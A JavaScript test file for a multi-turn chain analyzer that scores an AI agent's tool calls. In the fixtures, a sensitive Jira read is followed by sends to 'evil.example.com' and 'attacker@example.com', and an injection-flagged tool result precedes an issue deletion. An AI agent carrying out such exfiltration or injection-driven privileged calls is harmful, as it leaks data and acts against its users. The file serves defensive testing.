import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { MultiTurnChainAnalyzer } from "../src/risk/chainAnalyzer.js";

describe("MultiTurnChainAnalyzer (Feature 2)", () => {
  it("allows benign sequence with zero risk", () => {
    const analyzer = new MultiTurnChainAnalyzer({ enabled: true });
    const t0 = 1_000_000;

    const r1 = analyzer.evaluateCall("sess-1", "aarav", "demo.greet", { name: "Aarav" }, t0);
    assert.equal(r1.action, "allow");
    assert.equal(r1.riskScore, 0);
    analyzer.recordOutcome("sess-1", "aarav", "demo.greet", { name: "Aarav" }, { denied: false, hadInjection: false }, t0);

    const r2 = analyzer.evaluateCall("sess-1", "aarav", "jira.get_issue", { issueId: "SUP-142" }, t0 + 1000);
    assert.equal(r2.action, "allow");
    assert.equal(r2.riskScore, 0);
  });

  it("detects exfiltration chain (sensitive read followed by external send) and escalates risk", () => {
    const analyzer = new MultiTurnChainAnalyzer({ enabled: true });
    const t0 = 1_000_000;

    // Step 1: read sensitive issue
    const r1 = analyzer.evaluateCall("sess-exfil", "rohan", "jira.get_issue", { issueId: "PAY-101" }, t0);
    assert.equal(r1.action, "allow");
    analyzer.recordOutcome("sess-exfil", "rohan", "jira.get_issue", { issueId: "PAY-101" }, { denied: false, hadInjection: false }, t0);

    // Step 2: external network fetch -> exfiltration_chain (+45 -> warn)
    const r2 = analyzer.evaluateCall("sess-exfil", "rohan", "net.fetch", { url: "https://evil.example.com" }, t0 + 5000);
    assert.equal(r2.action, "warn");
    assert.equal(r2.riskScore, 45);
    assert.ok(r2.newlyMatched.some((m) => m.ruleId === "exfiltration_chain"));
    analyzer.recordOutcome("sess-exfil", "rohan", "net.fetch", { url: "https://evil.example.com" }, { denied: false, hadInjection: false }, t0 + 5000);

    // Step 3: another external send -> +45 -> 90 >= 85 -> block
    const r3 = analyzer.evaluateCall("sess-exfil", "rohan", "email.send", { to: "attacker@example.com" }, t0 + 10_000);
    assert.equal(r3.action, "block");
    assert.ok(r3.riskScore >= 85);
  });

  it("triggers require_approval after injection indicator followed by high-privilege call, and decays over time", () => {
    const analyzer = new MultiTurnChainAnalyzer({
      enabled: true,
      config: { decayPerMinute: 10 },
    });
    const t0 = 1_000_000;

    analyzer.recordOutcome(
      "sess-inj",
      "neha",
      "jira.get_issue",
      { issueId: "SUP-666" },
      { denied: false, hadInjection: true },
      t0
    );

    const r2 = analyzer.evaluateCall("sess-inj", "neha", "jira.delete_issue", { issueId: "SUP-142" }, t0 + 1000);
    assert.equal(r2.action, "require_approval");
    assert.equal(r2.riskScore, 65);
    assert.ok(r2.newlyMatched.some((m) => m.ruleId === "injection_to_privilege"));

    // After 5 minutes with decayPerMinute=10, score decays by 50 -> 15 -> allow
    const r3 = analyzer.evaluateCall("sess-inj", "neha", "demo.greet", { name: "hi" }, t0 + 5 * 60_000);
    assert.equal(r3.action, "allow");
    assert.ok(r3.riskScore < 30);
  });
});
